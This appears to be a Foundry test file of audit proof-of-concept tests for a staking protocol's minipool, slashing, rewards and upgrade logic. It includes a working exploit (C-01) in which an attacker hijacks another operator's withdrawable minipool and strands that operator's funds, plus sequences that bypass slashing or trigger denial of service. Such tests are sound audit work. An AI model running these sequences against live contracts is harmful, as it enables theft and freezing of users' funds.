// SPDX-License-Identifier: GPL-3.0-only
pragma solidity 0.8.17;

import "../unit/utils/BaseTest.sol";

/// Reviewer C (state over time) proofs. Each test PASSES while the bug exists.
contract ReviewCTest is BaseTest {
	using FixedPointMathLib for uint256;

	address internal nodeOp;
	address internal nodeID;

	function setUp() public override {
		super.setUp();
		nodeOp = getActorWithTokens("nodeOp", 10_000 ether, 10_000 ether);
		nodeID = address(0xA11CE);
	}

	function _stake(address who, uint256 amt) internal {
		vm.startPrank(who);
		ggp.approve(address(staking), amt);
		staking.stakeGGP(amt);
		vm.stopPrank();
	}

	function _fundLiquidity(uint256 amt) internal {
		rialto.depositggAVAX(amt + amt.divWadDown(dao.getTargetGGAVAXReserveRate()));
	}

	/// C-01: any GGP staker can overwrite a Withdrawable minipool of another owner before the owner
	/// withdraws; the original owner's AVAX + rewards become unwithdrawable by them.
	function test_C01_hijackWithdrawableMinipool() public {
		_stake(nodeOp, 100 ether);
		vm.prank(nodeOp);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, 14 days, 0.02 ether, 1000 ether);
		_fundLiquidity(1000 ether);
		rialto.processMinipoolStart(nodeID);
		skip(14 days);
		rialto.processMinipoolEndWithRewards(nodeID);
		MinipoolManager.Minipool memory mp = minipoolMgr.getMinipoolByNodeID(nodeID);
		assertEq(mp.status, uint256(MinipoolStatus.Withdrawable));
		uint256 owed = mp.avaxNodeOpAmt + mp.avaxNodeOpRewardAmt;
		assertGt(owed, 1000 ether);

		// attacker: an ordinary staker with the minimum collateral
		address attacker = getActorWithTokens("attacker", 1000 ether, 100 ether);
		_stake(attacker, 100 ether);
		vm.prank(attacker);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, 14 days, 0.02 ether, 1000 ether);

		mp = minipoolMgr.getMinipoolByNodeID(nodeID);
		assertEq(mp.owner, attacker);
		assertEq(mp.status, uint256(MinipoolStatus.Prelaunch));
		assertEq(mp.avaxNodeOpRewardAmt, 0);

		// original owner can no longer withdraw what they are owed
		vm.prank(nodeOp);
		vm.expectRevert(MinipoolManager.OnlyOwner.selector);
		minipoolMgr.withdrawMinipoolFunds(nodeID);

		// the original owner's AVAX stake record is still counted, nothing can release it
		assertEq(staking.getAVAXStake(nodeOp), 1000 ether);

		// attacker cancels after moratorium and gets only their own deposit back; nodeOp's owed AVAX stays stuck
		skip(5 days);
		uint256 vaultBefore = vault.balanceOf("MinipoolManager");
		vm.prank(attacker);
		minipoolMgr.cancelMinipool(nodeID);
		assertEq(vault.balanceOf("MinipoolManager"), vaultBefore - 1000 ether);
		assertEq(vault.balanceOf("MinipoolManager"), owed); // stranded
	}

	/// C-02: the cancel moratorium is measured from the staker's rewardsStartTime (first minipool ever),
	/// not from the creation of the minipool being canceled.
	function test_C02_cancelMoratoriumBypassedForNewMinipool() public {
		vm.prank(guardian);
		store.setUint(keccak256("ProtocolDAO.MinipoolCancelMoratoriumSeconds"), 5 days);
		_stake(nodeOp, 200 ether);
		vm.startPrank(nodeOp);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, 14 days, 0.02 ether, 1000 ether);
		vm.stopPrank();

		skip(10 days);
		address nodeID2 = address(0xB0B);
		vm.deal(nodeOp, 1000 ether);
		vm.startPrank(nodeOp);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID2, 14 days, 0.02 ether, 1000 ether);
		// same block: the new minipool is 0 seconds old, still cancel succeeds
		minipoolMgr.cancelMinipool(nodeID2);
		vm.stopPrank();
		assertEq(minipoolMgr.getMinipoolByNodeID(nodeID2).status, uint256(MinipoolStatus.Canceled));
	}

	/// C-03: after recreateMinipool, recordStakingStart adds the full compounded amount to the high-water mark
	/// on top of the previous cycle's value, so high water exceeds any AVAX ever assigned at once.
	function test_C03_highWaterInflatedOnRecreate() public {
		_stake(nodeOp, 200 ether);
		vm.prank(nodeOp);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, 14 days, 0.02 ether, 1000 ether);
		_fundLiquidity(5000 ether);
		rialto.processMinipoolStart(nodeID);
		assertEq(staking.getAVAXAssignedHighWater(nodeOp), 1000 ether);
		skip(14 days);
		rialto.processMinipoolEndWithRewards(nodeID);
		vm.prank(address(rialto));
		minipoolMgr.recreateMinipool(nodeID);
		uint256 assigned = staking.getAVAXAssigned(nodeOp);
		assertGt(assigned, 1000 ether);
		skip(1);
		rialto.processMinipoolStart(nodeID);
		uint256 hw = staking.getAVAXAssignedHighWater(nodeOp);
		emit log_named_uint("assigned now", assigned);
		emit log_named_uint("high water", hw);
		// max AVAX ever assigned simultaneously is `assigned`; high water is ~2x that
		assertEq(hw, 1000 ether + assigned);
		assertGt(hw, assigned);
	}

	/// C-04: slash amount uses the full requested duration and the current GGP price; once it exceeds the
	/// staked GGP, recordStakingEnd(…, 0 rewards) underflows and reverts. The only exit is recordStakingError
	/// (Staking -> Error), which returns the node operator's AVAX with no slash at all.
	function test_C04_slashRevertsAfterPriceDrop_noSlashExit() public {
		_stake(nodeOp, 100 ether); // exactly 10% (min) collateral at price 1
		vm.prank(nodeOp);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, 365 days, 0.02 ether, 1000 ether);
		_fundLiquidity(1000 ether);
		rialto.processMinipoolStart(nodeID);
		skip(365 days);
		// GGP price drops 10% during the validation period
		rialto.setGGPPriceInAVAX(0.9 ether, block.timestamp);

		MinipoolManager.Minipool memory mp = minipoolMgr.getMinipoolByNodeID(nodeID);
		uint256 total = mp.avaxNodeOpAmt + mp.avaxLiquidStakerAmt;
		vm.prank(address(rialto));
		vm.expectRevert(); // arithmetic underflow in Staking.decreaseGGPStake
		minipoolMgr.recordStakingEnd{value: total}(nodeID, block.timestamp, 0);

		// fallback path: error out -> no slash, node op keeps all GGP
		vm.prank(address(rialto));
		minipoolMgr.recordStakingError{value: total}(nodeID, bytes32("x"));
		assertEq(staking.getGGPStake(nodeOp), 100 ether);
		assertEq(minipoolMgr.getMinipoolByNodeID(nodeID).ggpSlashAmt, 0);
	}

	/// C-08: slash is computed on the full requested `duration`, not on the period actually validated
	/// (endTime - startTime, i.e. one 14-day cycle), so a node op is slashed for a year after 14 days.
	function test_C08_slashUsesFullDurationNotActualPeriod() public {
		_stake(nodeOp, 100 ether);
		vm.prank(nodeOp);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, 365 days, 0.02 ether, 1000 ether);
		_fundLiquidity(1000 ether);
		rialto.processMinipoolStart(nodeID);
		uint256 start = block.timestamp;
		skip(14 days);
		rialto.processMinipoolEndWithoutRewards(nodeID);
		MinipoolManager.Minipool memory mp = minipoolMgr.getMinipoolByNodeID(nodeID);
		uint256 fairSlash = minipoolMgr.calculateGGPSlashAmt(minipoolMgr.getExpectedAVAXRewardsAmt(mp.endTime - start, 1000 ether));
		emit log_named_uint("slashed", mp.ggpSlashAmt);
		emit log_named_uint("fair (actual period)", fairSlash);
		assertEq(mp.ggpSlashAmt, 100 ether);
		assertGt(mp.ggpSlashAmt, fairSlash * 20);
		assertEq(staking.getGGPStake(nodeOp), 0);
	}

	/// C-05:recordStakingError never decreases minipoolCount; after the operator withdraws, count stays 1 forever,
	/// and the multisig recreating from Error increments it again.
	function test_C05_errorLeaksMinipoolCount() public {
		_stake(nodeOp, 100 ether);
		vm.prank(nodeOp);
		minipoolMgr.createMinipool{value: 1000 ether}(nodeID, 14 days, 0.02 ether, 1000 ether);
		_fundLiquidity(1000 ether);
		vm.startPrank(address(rialto));
		minipoolMgr.claimAndInitiateStaking(nodeID);
		minipoolMgr.recordStakingError{value: 2000 ether}(nodeID, bytes32("err"));
		vm.stopPrank();
		vm.prank(nodeOp);
		minipoolMgr.withdrawMinipoolFunds(nodeID);
		assertEq(minipoolMgr.getMinipoolByNodeID(nodeID).status, uint256(MinipoolStatus.Finished));
		assertEq(staking.getAVAXAssigned(nodeOp), 0);
		assertEq(staking.getAVAXStake(nodeOp), 0);
		assertEq(staking.getMinipoolCount(nodeOp), 1); // no active minipool, count still 1
	}

	/// C-06: upgradeExistingContract with the same name (the normal upgrade) deletes the name->address entry of
	/// the NEW contract, so every getContractAddress(name) lookup reverts afterwards.
	function test_C06_upgradeExistingContractBricksName() public {
		ClaimNodeOp newNop = new ClaimNodeOp(store, ggp);
		vm.prank(guardian);
		dao.upgradeExistingContract(address(newNop), "ClaimNodeOp", address(nopClaim));
		assertEq(store.getAddress(keccak256(abi.encodePacked("contract.address", "ClaimNodeOp"))), address(0));
		// rewards cycle now reverts (needs ClaimNodeOp address)
		skip(dao.getRewardsCycleSeconds());
		vm.expectRevert();
		rewardsPool.startRewardsCycle();
	}

	/// C-07: when no multisig is enabled (e.g. after Ocyticus.pauseEverything, which resumeEverything does not undo),
	/// the permissionless startRewardsCycle divides by zero and reverts.
	function test_C07_rewardsCycleRevertsWithNoEnabledMultisig() public {
		vm.prank(guardian);
		ocyticus.addDefender(guardian);
		vm.startPrank(guardian);
		ggp.approve(address(vault), 1_000_000 ether);
		vault.depositToken("RewardsPool", ggp, 1_000_000 ether);
		ocyticus.pauseEverything();
		ocyticus.resumeEverything();
		vm.stopPrank();
		skip(dao.getRewardsCycleSeconds());
		assertTrue(rewardsPool.canStartRewardsCycle());
		vm.expectRevert(abi.encodeWithSignature("Panic(uint256)", 0x12));
		rewardsPool.startRewardsCycle();
	}
}
